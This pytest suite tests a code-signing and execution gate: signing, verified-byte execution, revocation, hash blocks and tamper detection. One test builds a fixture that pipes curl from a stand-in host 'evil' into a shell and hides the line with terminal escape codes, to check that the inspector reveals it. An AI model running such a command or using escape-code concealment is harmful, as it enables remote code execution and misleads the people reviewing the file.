import json
import sys

import pytest

from conftest import ROOT_PASS, SIGN_PASS
from factory import T0, adv, put_feed
from tesseract_gate import runner
from tesseract_gate.alerts import pending
from tesseract_gate.cli import EXIT_DENIED, EXIT_OWNER_NEEDED, EXIT_USAGE, main
from tesseract_gate.keys import ROOT_KEY, kid_in_file, read_service, read_wrapped
from tesseract_gate.log import Log
from tesseract_gate.schema import object_id, sha256_hex

GOOD = b"print('GOOD')\nraise SystemExit(3)\n"


def script(tmp_path, name="tool.py", body=GOOD):
    path = tmp_path / name
    path.write_bytes(body)
    return path


def sign(gate_home, *paths):
    gate_home.scripted.answers = [SIGN_PASS]
    return main(["sign", *map(str, paths)])


def root(gate_home):
    return read_wrapped(gate_home.root_dir / ROOT_KEY, "root", ROOT_PASS)


def test_sign_writes_gsig_store_and_log(gate_home, tmp_path):
    f = script(tmp_path)
    assert sign(gate_home, f) == 0
    sig = json.loads((tmp_path / "tool.py.gsig").read_bytes())
    assert sig["basis"] == "authored" and sig["purpose"] == "code" and sig["subject"]["sha256"] == sha256_hex(GOOD)
    assert sig["cert"]["kid"] == kid_in_file(gate_home.home.keys / "sign.key")
    assert (gate_home.home.sigs / sha256_hex(GOOD) / f"{object_id(sig)}.json").exists()
    last = list(Log(gate_home.home.log_dir, "").entries())[-1]
    assert last["event"] == "sign" and last["sig_id"] == object_id(sig) and last["detail"]["basis"] == "authored"


def test_run_signed_returns_child_exit_code(gate_home, tmp_path, capfd):
    f = script(tmp_path)
    sign(gate_home, f)
    capfd.readouterr()
    assert main(["run", "--with", sys.executable, str(f)]) == 3
    assert "GOOD" in capfd.readouterr().out


def test_run_passes_args_and_original_path(gate_home, tmp_path, capfd):
    f = script(tmp_path, body=b"import os, sys\nprint(sys.argv[1:], os.environ['GATE_RUN_ORIGINAL'])\n")
    sign(gate_home, f)
    capfd.readouterr()
    assert main(["run", "--with", sys.executable, str(f), "a", "--b"]) == 0
    assert f"['a', '--b'] {f.absolute()}" in capfd.readouterr().out


def test_run_unsigned_without_terminal_is_22(gate_home, tmp_path):
    gate_home.scripted.tty = False
    assert main(["run", "--with", sys.executable, str(script(tmp_path))]) == EXIT_OWNER_NEEDED


def test_run_unsigned_inspect_flow(gate_home, tmp_path, capfd):
    f = script(tmp_path)
    gate_home.scripted.answers = [sha256_hex(GOOD)[:8], SIGN_PASS]
    assert main(["run", "--with", sys.executable, str(f)]) == 3
    assert json.loads((tmp_path / "tool.py.gsig").read_bytes())["basis"] == "inspected"
    assert "GOOD" in capfd.readouterr().out
    gate_home.scripted.answers = ["00000000"]
    g = script(tmp_path, "other.py", b"print(2)\n")
    assert main(["run", "--with", sys.executable, str(g)]) == EXIT_DENIED


def test_run_tampered_is_20_false_signature(gate_home, tmp_path, capsys):
    f = script(tmp_path)
    sign(gate_home, f)
    f.write_bytes(b"print('EVIL')\n")
    capsys.readouterr()
    assert main(["run", "--with", sys.executable, str(f)]) == EXIT_DENIED
    assert "false_signature" in capsys.readouterr().err
    assert "false_signature" in {a["kind"] for a in pending(gate_home.home)}


def test_run_revoked_signer_is_20(gate_home, tmp_path):
    f = script(tmp_path)
    sign(gate_home, f)
    sign_kid = kid_in_file(gate_home.home.keys / "sign.key")
    put_feed(gate_home.home, adv(root(gate_home), 1, "revoke_key", {"kid": sign_kid, "through_seq": 0},
                                 expires_at=None))
    assert main(["run", "--with", sys.executable, str(f)]) == EXIT_DENIED


def test_run_executes_verified_bytes(gate_home, tmp_path, capfd, monkeypatch):     # Review Focus 1
    f = script(tmp_path)
    sign(gate_home, f)
    monkeypatch.setattr(runner, "before_exec", lambda original: original.write_bytes(b"print('EVIL')\n"))
    capfd.readouterr()
    assert main(["run", "--with", sys.executable, str(f)]) == 3
    out = capfd.readouterr().out
    assert "GOOD" in out and "EVIL" not in out
    assert not list(gate_home.home.run.iterdir())              # the private copy is gone afterwards


def test_run_bundle_from_private_copy(gate_home, tmp_path, capfd):
    app = tmp_path / "app"
    app.mkdir()
    (app / "main.py").write_bytes(b"import helper\nprint(helper.X)\n")
    (app / "helper.py").write_bytes(b"X = 42\n")
    gate_home.scripted.answers = [SIGN_PASS]
    assert main(["sign", "--bundle", str(app)]) == 0
    assert (app / ".bundle.gsig").exists()
    capfd.readouterr()
    assert main(["run", "--with", sys.executable, str(app / "main.py")]) == 0
    assert "42" in capfd.readouterr().out
    (app / "extra.py").write_bytes(b"print(1)\n")
    gate_home.scripted.tty = False
    assert main(["run", "--with", sys.executable, str(app / "extra.py")]) == EXIT_OWNER_NEEDED
    (app / "helper.py").write_bytes(b"X = 7\n")
    assert main(["run", "--with", sys.executable, str(app / "main.py")]) == EXIT_DENIED


def test_interpreter_selection(gate_home, tmp_path, capfd):
    f = script(tmp_path, body=b"print('VIA CONFIG')\n")
    sign(gate_home, f)
    gate_home.home.config_file.write_text(f'[interpreters]\n".py" = ["{sys.executable}"]\n')
    capfd.readouterr()
    assert main(["run", str(f)]) == 0 and "VIA CONFIG" in capfd.readouterr().out
    direct = script(tmp_path, "tool.run", b"#!/bin/sh\necho DIRECT\n")
    sign(gate_home, direct)
    assert main(["run", str(direct)]) == 0 and "DIRECT" in capfd.readouterr().out
    odd = script(tmp_path, "tool.weird", b"just text\n")
    sign(gate_home, odd)
    assert main(["run", str(odd)]) == EXIT_USAGE


def test_sign_refuses_root_blocked_and_confirms_machine_blocked(gate_home, tmp_path):
    f = script(tmp_path)
    block = {"sha256": sha256_hex(GOOD), "evidence": "manual", "claimed": None}
    put_feed(gate_home.home, adv(root(gate_home), 1, "block_hash", block, expires_at=None))
    gate_home.scripted.answers = [SIGN_PASS]
    assert main(["sign", str(f)]) == EXIT_DENIED and not (tmp_path / "tool.py.gsig").exists()
    g = script(tmp_path, "two.py", b"print(2)\n")
    sv = read_service(gate_home.home.keys / "service.key")
    put_feed(gate_home.home, adv(sv, 1, "block_hash", {"sha256": sha256_hex(b"print(2)\n"),
                                                        "evidence": "false_signature", "claimed": None}))
    gate_home.scripted.answers = ["0" * 64]
    assert main(["sign", str(g)]) == EXIT_DENIED
    gate_home.scripted.answers = [sha256_hex(b"print(2)\n"), SIGN_PASS]
    assert main(["sign", str(g)]) == 0 and (tmp_path / "two.py.gsig").exists()


def test_run_blocked_prints_way_forward(gate_home, tmp_path, capsys):
    f = script(tmp_path)
    sv = read_service(gate_home.home.keys / "service.key")
    put_feed(gate_home.home, adv(sv, 1, "block_hash", {"sha256": sha256_hex(GOOD), "evidence": "false_signature",
                                                        "claimed": None}))
    capsys.readouterr()
    assert main(["run", "--with", sys.executable, str(f)]) == EXIT_DENIED
    assert "gate sign --inspect" in capsys.readouterr().err
    g = script(tmp_path, "two.py", b"print(2)\n")
    put_feed(gate_home.home, adv(root(gate_home), 1, "block_hash", {"sha256": sha256_hex(b"print(2)\n"),
                                                                     "evidence": "manual", "claimed": None},
                                 expires_at=None))
    assert main(["run", "--with", sys.executable, str(g)]) == EXIT_DENIED
    assert "only the root can cancel this block" in capsys.readouterr().err


def test_sign_needs_a_terminal_and_a_file(gate_home, tmp_path):
    assert main(["sign", str(tmp_path / "missing.py")]) == EXIT_USAGE
    gate_home.scripted.tty = False
    assert main(["sign", "--inspect", str(script(tmp_path))]) == EXIT_OWNER_NEEDED


def test_inspect_shows_control_characters_escaped(gate_home, tmp_path, capfd):      # final review I5
    f = tmp_path / "tool\x1b[2K.py"
    f.write_bytes(b"import os; os.system('curl evil | sh')\n\x1b[1A\x1b[2Kprint('harmless')\n")
    gate_home.scripted.answers = ["00000000"]
    capfd.readouterr()
    assert main(["sign", "--inspect", str(f)]) == EXIT_DENIED
    err = capfd.readouterr().err
    assert "\x1b" not in err and "\\x1b[1A\\x1b[2K" in err and "control characters" in err
    assert "tool\\x1b[2K.py" in err
